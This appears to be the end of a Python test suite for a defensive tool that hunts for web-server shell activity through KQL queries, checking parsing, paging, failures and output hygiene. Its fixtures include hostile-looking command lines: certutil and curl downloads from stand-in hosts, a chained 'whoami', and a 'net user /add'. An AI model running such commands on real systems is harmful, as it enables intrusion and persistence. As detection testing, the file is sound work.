    check("categories: the brief's, each compiled ASCII", list(hb.CATEGORIES) == CATS[:-1] and all(rx.flags & re.ASCII for rx in hb.CATEGORIES.values()))
    RE2_NO = re.compile(r"\(\?[=!<>]|\(\?P[<=]|\\[1-9]|\\Z|[*+?}]\+|\\[uUN]")
    for c, rx in hb.CATEGORIES.items():
        check(f"category {c}: RE2-safe (no lookaround, backreference, \\Z, possessive or atomic group, \\u escape)", not RE2_NO.search(rx.pattern))
    SYSRX = re.compile(hb.SYSDIR)
    for path, want in (("c:\\windows\\microsoft.net\\framework64\\v4.0.30319\\vbc.exe", True), ("c:\\windows\\microsoft.net\\framework\\v2.0.50727", True),
                       ("c:\\windows\\system32\\conhost.exe", True), ("d:\\windows\\syswow64\\werfault.exe", True), ("c:\\windows\\system32", True),
                       ("c:\\windows\\system32\\x", False), ("c:\\windows\\system32\\x\\conhost.exe", False), ("c:\\windows\\temp\\conhost.exe", False),
                       ("c:\\inetpub\\wwwroot\\bin\\vbc.exe", False), ("c:\\windows\\system32\\cmd.exe", False)):
        check(f"compile folder: {path} -> {want}", bool(SYSRX.match(path)) is want)
    check("the compile-folder regex is RE2-safe too", not RE2_NO.search(hb.SYSDIR))
    # a URL's host[:port], never a user or a password before an @. {pw} and {n} are made here: no literal in the repository reads as one
    made = lambda t: t.format(pw=secrets.token_hex(3) + "@" + secrets.token_hex(3) + "!", n=secrets.randbelow(90000) + 10000, h=secrets.token_hex(2))
    host = lambda rx, text: (lambda m: m.group(1) if m else "")(re.search(rx, text, re.ASCII))
    for text, want in (("curl.exe https://svc:{pw}@files.example/x", ""), ("curl.exe https://u:{h}/{h}@host.example", ""),
                       ("curl.exe https://user@host.example/x", ""), ("curl.exe https://tok:{n}@host.example/", ""), ("curl.exe https://{n}:{h}{h}@host.example", ""),
                       ("curl.exe -o a.exe http://1.2.3.4:8080/a.exe", "1.2.3.4:8080"), ("powershell.exe iwr 'http://x.example/a' -outfile b", "x.example"),
                       ("cmd.exe /c curl http://host.example&&whoami", "host.example"), ("cmd.exe /c curl http://host.example/a;b&whoami", "host.example"),
                       ("certutil.exe -urlcache -f http://[2001:db8::1]:81/a a", "[2001:db8::1]:81"),
                       ("curl.exe https://a:{h}@first.example/x https://second.example/y", "second.example"),
                       ("curl.exe https://plain.example", "plain.example"), ("curl.exe https://q.example/p?mail=a@b.example", ""),
                       ('wget.exe "https://quoted.example/p q"', "quoted.example")):
        check(f"URLHOST: {text!r} -> {want!r}", host(hb.URLHOST, made(text)) == want)
    for text, want in (("https://svc:{pw}@files.example/x", ""), ("svc:{pw}@files.example", ""), ("user@files.example/x", ""),
                       ("files.example", "files.example"), ("files.example/path?x=1", "files.example"), ("https://files.example:443/path", "files.example"),
                       ("files.example:443", "files.example"), ("https://files.example/p?mail=a@b", ""), ("[2001:db8::1]:443", "[2001:db8::1]"),
                       ("net user bob {h}{h}! /add", "")):
        check(f"RHOST: {text!r} -> {want!r}", host(hb.RHOST, made(text)) == want)
    for name, rx in (("URLHOST", hb.URLHOST), ("RHOST", hb.RHOST)):
        check(f"{name} is RE2-safe", not RE2_NO.search(rx))

    # ---- 6. nothing found anywhere ---------------------------------------------------------------------------------------
    rc, out, od = run([{"when": [""], "mode": "empty"}], access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    E_od, s = od, summary(od)
    check("nothing found: exits 0", rc == 0 and "Traceback" not in out)
    check("nothing found: every step found nothing", [s.get("steps", {}).get(k, {}).get("result") for k in STEPS] == ["found nothing"] * len(STEPS))
    check("nothing found: the four limits are there", len(s.get("limits", [])) == 4 and any("inside the worker" in x for x in s["limits"])
          and any("depth 4" in x and "depth 3" in x for x in s["limits"]))
    nw = s.get("workspaces", {}).get("ws-a", {})
    check("nothing found: each follow-up had nothing to follow, and none of them is 'not run'",
          {k: nw.get("nothing_to_follow", {}).get(k) for k in FOLLOWUPS} == dict.fromkeys(FOLLOWUPS, "nothing to follow: worker_chains found no chain")
          and nw.get("not_run") == {})
    tab = what_ran(od)
    check("nothing found: what_ran reads each follow-up as found nothing, with why",
          all(tab.get((f"{k} ({PACK})", "ws-a")) == "found nothing (nothing to follow: worker_chains found no chain)" for k in FOLLOWUPS))
    rec = js(od, f"behaviour_{PACK}_findings.json")
    check("nothing found: the findings read is empty and a clean answer", rec["result"] == [] and rec["http_status"] == 200)

    # ---- 7. before_window: an attack that began before window_start shows only there ------------------------------------
    named = wfr("dev-n", "named by the threat", "c:\\windows\\temp", before=1, inw=0, new=0)
    for what, step, row, want in (("marker", "worker_baseline", bl("dev-m", "cmd.exe", 3, marker=2), [1, 0, 0, 1]),
                                  ("dumping", "worker_baseline", bl("dev-d", "cmd.exe", 3, dumping=1), [0, 1, 0, 1]),
                                  ("named_file", "worker_files", named, [0, 0, 1, 1])):
        rc, out, od = run([ans(step, row), ans(step, row, ws="ws-b")], access(("ws-a", ALL), ("ws-b", ALL)),
                          {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
        bw = summary(od).get("steps", {}).get("before_window", {})
        check(f"before_window: {what} alone is found something, counted once across two workspaces",
              bw.get("result") == "found something" and [bw.get(k) for k in ("marker", "dumping", "named_file", "devices")] == want
              and bw.get("read") == "worker_baseline, worker_files")
    rc, out, od = run([fail("worker_baseline")], access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("before_window: a failed worker_baseline is NOT ASSESSED",
          summary(od).get("steps", {}).get("before_window", {}).get("result") == "NOT ASSESSED (failed or answered in part: worker_baseline in ws-a)")

    # ---- 8. failed, partial and cut answers, caps, a workspace with no access ----------------------------------------------
    rc, out, od = run([fail("worker_chains")], access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    F_od, s = od, summary(od)
    check("500: exits 3 with a FAILED line naming the step and the workspace", rc == 3 and f"FAILED: worker_chains ({PACK}) in ws-a (HTTP 500)" in out)
    check("500: what rests on it reads NOT ASSESSED",
          all(s["steps"][k]["result"].startswith("NOT ASSESSED") for k in ("got_in", "what_next", "pattern", "sender", "files", "network")))
    check("500: the follow-ups are not run, naming the step not fully assessed",
          {s["workspaces"]["ws-a"]["not_run"].get(k) for k in FOLLOWUPS} == {"worker_chains was not fully assessed"})
    check("500 everywhere: the findings read says failed, never a clean empty answer", js(od, f"behaviour_{PACK}_findings.json")["http_status"] == "failed")
    for step, verdict, wanted in (("worker_files", "files", "NOT ASSESSED (failed or answered in part: worker_files in ws-a)"),
                                  ("tree_network", "network", "NOT ASSESSED (failed or answered in part: tree_network in ws-a)"),
                                  ("worker_deep", "got_in", "NOT ASSESSED (failed or answered in part: worker_deep in ws-a)")):
        rc, out, od = run([fail(step)], access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
        check(f"{step} 500: the {verdict} verdict reads NOT ASSESSED", summary(od)["steps"][verdict]["result"] == wanted)
    noacc = {"workspaces_unreadable": ["ws-b"], "failed_queries": [{"query": "workspace", "where": "ws-b", "status": "HTTP 403", "kind": "no access", "later": "workspaces"}]}
    rc, out, od = run([], access(("ws-a", ALL), extra=noacc), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("403 workspace: carried as no access, exit 4", rc == 4 and "NOT ASSESSED (no access): workspace ws-b" in out and "FAILED: " not in out)
    check("403 workspace: named in workspaces_not_assessed", "ws-b" in (js(od, "behaviour-summary.json") or {}).get("workspaces_not_assessed", {}))
    rc, out, od = run([fail("worker_chains", "partial")], access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    H_od, s = od, summary(od)
    check("partial: exits 3 with a PARTIAL line, got_in not fully assessed, the findings read partial",
          rc == 3 and f"PARTIAL: worker_chains ({PACK}) in ws-a" in out and s["steps"]["got_in"]["result"].startswith("NOT ASSESSED")
          and js(od, f"behaviour_{PACK}_findings.json")["http_status"] == "partial")
    one_chain = ans("worker_chains", ch("z1", "cmd.exe"))
    rc, out, od = run([ans("tree_coverage", *[cov(f"d{n}") for n in range(5001)]), one_chain], access(("ws-a", ALL)),
                      {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("5,001 rows: cut, partial, exit 3, and no server has a baseline from it", rc == 3 and f"PARTIAL: tree_coverage ({PACK}) in ws-a" in out
          and [x["baseline"] for f in findings(od) for x in f["servers"]] == ["none: tree_coverage was not fully assessed"])
    rc, out, od = run([ans("tree_coverage", cov("z1")), one_chain, ans("worker_baseline", *[bl("z1", f"x{n}.exe", 1) for n in range(50001)])],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("50,001 baseline rows: partial, saying its own cap, and the chain is not compared, never SEEN BEFORE",
          rc == 3 and f"PARTIAL: worker_baseline ({PACK}) in ws-a" in out
          and [f.get("status") for f in (js(od, "behaviour-summary.json") or {}).get("failed_queries", [])] == ["more than 50,000 rows"]
          and [(f["tier"], f["kinds"], f["servers"][0]["baseline"]) for f in findings(od)] == [(ASK, ["not compared"], "none: worker_baseline was not fully assessed")])
    rc, out, od = run([ans("worker_chains", *[ch("z2", f"x{n}.exe", first=None) for n in range(5001)])], access(("ws-a", ALL)),
                      {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("5,001 chain rows are not a cut answer: worker_chains' cap is 20,000", rc == 0 and "PARTIAL" not in out and len(findings(od)) == 5001)
    cap = [ch("dz", f"x{n}.exe", first=T(12, n // 60 % 60, n % 60)) for n in range(501)]
    # the first page (from 11:30) answers one request, in flight at no first run here; the second answers none
    page1 = ans("request_origin", ro("dz", T(11), shape=False)) | {"when": ["cid-ws-a", "SHELLS", "11:30:00.000000Z"]}
    rc, out, od = run([page1, ans("tree_coverage", cov("dz")), ans("worker_chains", *cap)], access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    ro_q = summary(od).get("workspaces", {}).get("ws-a", {}).get("queries", {})
    check("pages: 501 first times to look up -> a page of 500 and a page of 1, each its own saved read, one step, nothing partial",
          query(od, "ws-a", "request_origin").count('\n  "dz", datetime(') == 500 and query(od, "ws-a", "request_origin_2").count('\n  "dz", datetime(') == 1
          and not os.path.exists(f"{od}/behaviour_{PACK}_ws-a_request_origin_3.json") and "PARTIAL" not in out and rc == 0
          and ro_q.get("request_origin") == {"status": 200, "rows": 1} and "request_origin_2" not in ro_q
          and f"behaviour_{PACK}_ws-a_request_origin_2.json" in (js(od, f"behaviour_{PACK}_findings.json") or {}).get("request", {}).get("from", []))
    check("pages: every sender looked up and answered", {(f["servers"][0]["sender"]["by"], f["servers"][0]["sender"]["assessed"]) for f in findings(od)}
          == {("not identified (0 in flight)", True)})
    # the second page fails: the step failed, as one query would, and no sender is assessed
    rc, out, od = run([{"when": ["cid-ws-a", "SHELLS", "12:38:20.000000Z"], "status": 500}, ans("tree_coverage", cov("dz")), ans("worker_chains", *cap)],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("pages: a failed page fails the step, and no sender is assessed", rc == 3 and f"FAILED: request_origin ({PACK}) in ws-a (HTTP 500)" in out
          and summary(od).get("workspaces", {}).get("ws-a", {}).get("queries", {}).get("request_origin", {}).get("status") == 500
          and {f["servers"][0]["sender"]["by"] for f in findings(od)} == {"not assessed"})
    # 5,001 first times: ten pages, then a cut; only the chain past the cut says so
    t5 = lambda n: f"2026-11-10T{12 + n // 3600:02d}:{n // 60 % 60:02d}:{n % 60:02d}Z"
    rc, out, od = run([ans("tree_coverage", cov("dy")), ans("worker_chains", *[ch("dy", f"x{n}.exe", first=t5(n)) for n in range(5001)])],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    by = collections.Counter(f["servers"][0]["sender"]["by"] for f in findings(od))
    check("pages: 5,001 first times -> ten pages, a PARTIAL line, and only the chain past the cut is not looked up",
          os.path.exists(f"{od}/behaviour_{PACK}_ws-a_request_origin_10.json") and not os.path.exists(f"{od}/behaviour_{PACK}_ws-a_request_origin_11.json")
          and f"PARTIAL: request_origin ({PACK}) in ws-a" in out and by == {"not identified (0 in flight)": 5000, "not looked up (past the first 5,000 first runs)": 1}
          and [(f["child"], f["servers"][0]["sender"]["assessed"]) for f in findings(od) if f["servers"][0]["sender"]["by"].startswith("not looked up")]
          == [("x5000.exe", False)])
    # a compared chain can make STOP AND VERIFY, so its first time is looked up before any that cannot, however late it is
    late = ch("dc", "cmd.exe", parent="vbc.exe", grand="w3wp.exe", depth=2, first=T(13, 0, 0), discovery=1)
    rc, out, od = run([ans("tree_coverage", cov("dc")), ans("worker_chains", *[ch("dn", f"x{n}.exe", first=T(12, n // 60 % 60, n % 60)) for n in range(501)], late)],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    q = query(od, "ws-a", "request_origin")
    check("cap: a compared chain's first time is looked up before those of chains that cannot be compared",
          f'\n  "dc", datetime({T(13, 0, 0)})' in q and q.count('\n  "dn", datetime(') == 499 and "between (datetime(2026-11-10T11:30:00.000000Z) .." in q)
    # each chain is looked up on one server before any chain is looked up on a second: 20 chains on 30 servers, one late chain on one
    srvs = [f"m{n:02d}" for n in range(30)]
    rows = [ch(d, f"j{j:02d}.exe", folder="c:\\app", first=T(12, j)) for d in srvs for j in range(20)] + [ch("m07", "late.exe", folder="c:\\app", first=T(15))]
    rc, out, od = run([ans("tree_coverage", *[cov(d) for d in srvs]), ans("worker_chains", *rows)], access(("ws-a", ALL)),
                      {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    shells = re.findall(r'\n  "(m\d\d)", datetime\(([^)]+)\)', query(od, "ws-a", "request_origin"))
    shells2 = re.findall(r'\n  "(m\d\d)", datetime\(([^)]+)\)', query(od, "ws-a", "request_origin_2"))
    check("moments: 601 to look up, two pages, every chain on one server first, the late one among them, nothing partial",
          len(shells) == 500 and shells[:21] == [("m00", T(12, j)) for j in range(20)] + [("m07", T(15))] and len(set(shells + shells2)) == 601
          and "PARTIAL" not in out and {f["servers"][0]["sender"]["assessed"] for f in findings(od)} == {True})
    # within one chain the compared server's moment first, though another server's came earlier
    rc, out, od = run([ans("tree_coverage", cov("ca")), ans("worker_chains", ch("na", "x.exe", folder="c:\\app", first=T(11)),
                                                          ch("ca", "x.exe", folder="c:\\app", first=T(12)), ch("nb", "y.exe", folder="c:\\app", first=T(10)))],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("moments: in one chain the compared server first, then each chain's next",
          re.findall(r'\n  "(\w+)", datetime\(', query(od, "ws-a", "request_origin")) == ["ca", "nb", "na"])
    order = lambda od: re.findall(r'\n  "(\w+)", datetime\(', query(od, "ws-a", "request_origin"))
    # a moment two chains share takes its best rank: pa's is first for y.exe, second for x.exe (pb ran x.exe earlier)
    rc, out, od = run([ans("worker_chains", ch("pb", "x.exe", folder="c:\\app", first=T(11)), ch("pa", "x.exe", folder="c:\\app", first=T(12)),
                           ch("pa", "y.exe", folder="c:\\app", first=T(12)), ch("pc", "z.exe", folder="c:\\app", first=T(13)))],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("moments: a moment two chains share takes the better of its ranks", order(od) == ["pb", "pa", "pc"])
    # two servers sharing the short name web07, one compared: their shared moment is a compared one, whichever chain came last
    rc, out, od = run([ans("tree_coverage", cov("wa") | {"DeviceName": "web07.a.corp.example"}),
                       ans("worker_chains", ch("wa", "x.exe", folder="c:\\app", name="web07.a.corp.example"),
                           ch("wb", "x.exe", folder="c:\\app", name="web07.b.corp.example"), ch("nz", "y.exe", folder="c:\\app", first=T(10)))],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("moments: a moment any compared chain asks about is a compared one", order(od) == ["web07", "nz"])
    # the same program from two folders is two chains
    rc, out, od = run([ans("worker_chains", ch("fa", "x.exe", folder="c:\\a", first=T(10)), ch("fb", "x.exe", folder="c:\\b", first=T(11)),
                           ch("fc", "y.exe", folder="c:\\a", first=T(12)))],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("moments: a chain is its folder too", order(od) == ["fa", "fb", "fc"])
    # the worker's own new addresses: at most 100 listed, all counted
    many_ips = [f"45.137.{n // 250}.{n % 250 + 1}" for n in range(100)]
    rc, out, od = run([ans("worker_own_network", {"DeviceId": "wn", "DeviceName": "wn.corp.example", "Count": 300, "First": T0, "Last": T0,
                                                  "NewAddresses": 150, "Addresses": many_ips, "Hosts": []})],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    fs = findings(od)
    check("worker network: 150 new addresses, 100 listed: says 150, lists 100",
          [f["what"] for f in fs] == [["the worker itself first reached 150 public address(es) in the window"]] and len(fs[0]["servers"][0]["addresses"]) == 100
          and summary(od).get("steps", {}).get("network", {}).get("worker_new_public_addresses") == 150)
    check("the sender query keeps the start of a request's path only when it has the threat's shape, and no host header or port",
          'UriStart=iff(Shape, substring(csUriStem, 0, 240), "")' in q and "csHost" not in q and "sPort" not in q)
    rc, out, od = run([ans("tree_coverage", cov("dg")), ans("worker_chains", ch("dg", "net.exe", account=1, access=1, encoded=1, download=1))],
                      access(("ws-a", ALL)), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    texts = [w for f in findings(od) for w in f["what"]]
    check(f"a finding's words: 'an account command', never 'a account' (got {[t[:22] for t in texts]})",
          any(t.startswith("an account command") for t in texts) and any(t.startswith("a download command") for t in texts)
          and not any(t.startswith(("a account", "a access", "a encoded")) for t in texts))
    rc, out, od = run([], access(("ws-c", {"W3CIISLog": 1.0})), {"window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    check("no workspace with process events: the findings read says not assessed, never a clean empty answer",
          js(od, f"behaviour_{PACK}_findings.json")["http_status"] == "not assessed")

    # ---- 9. steps that cannot run ---------------------------------------------------------------------------------------
    rc, out, od = run([], access(("ws-c", {"W3CIISLog": 1.0}), ("ws-d", dict(THREE)), ("ws-e", {"DeviceProcessEvents": 1})),
                      {"window_start": "2026-11-01", "behaviours": {PACK: {k: v for k, v in FULL.items() if k != "request_regex"}}})
    I_od, s = od, summary(od)
    c, dd, e = (s.get("workspaces", {}).get(w, {}) for w in ("ws-c", "ws-d", "ws-e"))
    check("no Device table: exits 0", rc == 0 and "Traceback" not in out)
    check("no Device table: each Device step is not run, with the table it lacks",
          all(c.get("not_run", {}).get(k, "").startswith("the workspace has no Device") for k in PHASE1[:8]))
    check("a step that needs two tables names the one missing", e.get("not_run", {}).get("tree_files") == "the workspace has no DeviceFileEvents"
          and e.get("not_run", {}).get("tree_network") == "the workspace has no DeviceNetworkEvents")
    check("no W3CIISLog: request_shape is not run, with that reason", dd.get("not_run", {}).get("request_shape") == "the workspace has no W3CIISLog")
    check("no request_regex: request_shape is not run, with its own reason", "request_regex" in c.get("not_run", {}).get("request_shape", ""))
    check("every phase-1 query's text is in the summary, run or not", all(k in c.get("query_text", {}) for k in PHASE1))
    check("a step no workspace could run reads NOT ASSESSED, never found nothing", s["steps"]["tried"]["result"].startswith("NOT ASSESSED (not run"))
    check("a table one workspace lacks is no gap when another ran the step",
          s["steps"]["got_in"]["result"] == "found nothing" and s["steps"]["coverage"]["result"] == "found nothing")

    # ---- 10. refusals and quoting ------------------------------------------------------------------------------------------
    tomorrow = (dt.datetime.now(dt.timezone.utc).date() + dt.timedelta(days=1)).isoformat()
    for what, ioc, raw, word in (("no behaviours key", {"name": "t"}, None, "no behaviour hunt"),
                                 ("an unknown pack", {"behaviours": {"zz-evil-pack": {}}}, None, "has: web-server-shell"),
                                 ("an unknown parameter", {"behaviours": {PACK: {"zzparam": ["w3wp.exe"]}}}, None, "takes: workers"),
                                 ("a worker name with a quote", {"behaviours": {PACK: {"workers": ['w3wp".exe']}}}, None, "workers"),
                                 ("a regex over 500 characters", {"behaviours": {PACK: {"request_regex": ["a" * 501]}}}, None, "request_regex"),
                                 ("a window_start that is not a date", {"window_start": "soon", "behaviours": {PACK: {}}}, None, "window_start"),
                                 ("a window_start later than today", {"window_start": tomorrow, "behaviours": {PACK: {}}}, None, "later than today"),
                                 ("ioc.json that is a list", [], None, "not a JSON object"),
                                 ("ioc.json that is not JSON", None, "{not json", "not a JSON object")):
        rc, out, od = run([], access(("ws-a", ALL)), ioc, raw=raw)
        check(f"refused, {what}: exit 2, named, nothing written", rc == 2 and word in out and os.listdir(od) == ["access.json"] and "Traceback" not in out)
    check("refused: an unknown pack's or parameter's name is never echoed", not any(x in "\n".join(said) for x in ("zz-evil-pack", "zzparam")))
    rc, out, od = run([], access(("ws-a", ALL)), {"behaviours": {PACK: {"workers": ['w3wp".exe']}}})
    check("refused: the bad value itself is not echoed", 'w3wp"' not in out)
    rx = 'a"b\\c'
    rc, out, od = run([], access(("ws-a", ALL)), {"behaviours": {PACK: {"request_regex": [rx], "artefact_regex": [rx], "command_markers": ['x"y']}}})
    check("a regex holding a quote and a backslash arrives as an escaped KQL string",
          'Uri matches regex "(?i)a\\"b\\\\c"' in query(od, "ws-a", "request_shape") and 'Full matches regex "(?i)a\\"b\\\\c"' in query(od, "ws-a", "worker_files")
          and 'is_marker = Text contains "x\\"y"' in query(od, "ws-a", "worker_chains"))

    # ---- 11. nothing that names a server, an account, an address or a command reaches stdout ------------------------------
    everything = "\n".join(said)
    for what, word in (("a device name", "corp.example"), ("a device name", "web05"), ("an account", W), ("an address", "185.220.101"),
                       ("an address", "91.92.240"), ("an address", "45.137.21.9"), ("an address", "10.0.0.5"), ("a host", "evil.example"),
                       ("a program", "rclone"), ("the stand-in's token", "STANDIN-TOKEN-MARKER")):
        check(f"stdout holds no {what} ({word})", word not in everything)

    # ---- 12. what_ran.py --------------------------------------------------------------------------------------------------
    tab = what_ran(R_od)
    check("what_ran: a behaviour step that found something", tab.get((f"worker_chains ({PACK})", "ws-a")) == "found something")
    check("what_ran: every step has its row", all((f"{k} ({PACK})", "ws-a") in tab for k in COLS))
    tab = what_ran(F_od)
    check("what_ran: a failed one reads FAILED", tab.get((f"worker_chains ({PACK})", "ws-a")) == "FAILED (HTTP 500)")
    check("what_ran: a step that could not follow a FAILED one is NOT ASSESSED (not run: ...), never found nothing",
          tab.get((f"request_origin ({PACK})", "ws-a")) == "NOT ASSESSED (not run: worker_chains was not fully assessed)")
    tab = what_ran(H_od)
    check("what_ran: a partial one never reads found nothing", tab.get((f"worker_chains ({PACK})", "ws-a")) == "NOT ASSESSED (partial answer: the rows that came are not all of them)")
    tab = what_ran(I_od)
    check("what_ran: a not-run one reads NOT ASSESSED (not run: ...)",
          (tab.get((f"request_shape ({PACK})", "ws-c")) or "").startswith("NOT ASSESSED (not run: no request_regex"))
finally:
    srv.kill()
    shutil.rmtree(tmp, ignore_errors=True)
sys.exit(1 if bad else 0)
PY
py=$!; wait "$py"; rc=$?; py=""
exit "$rc"
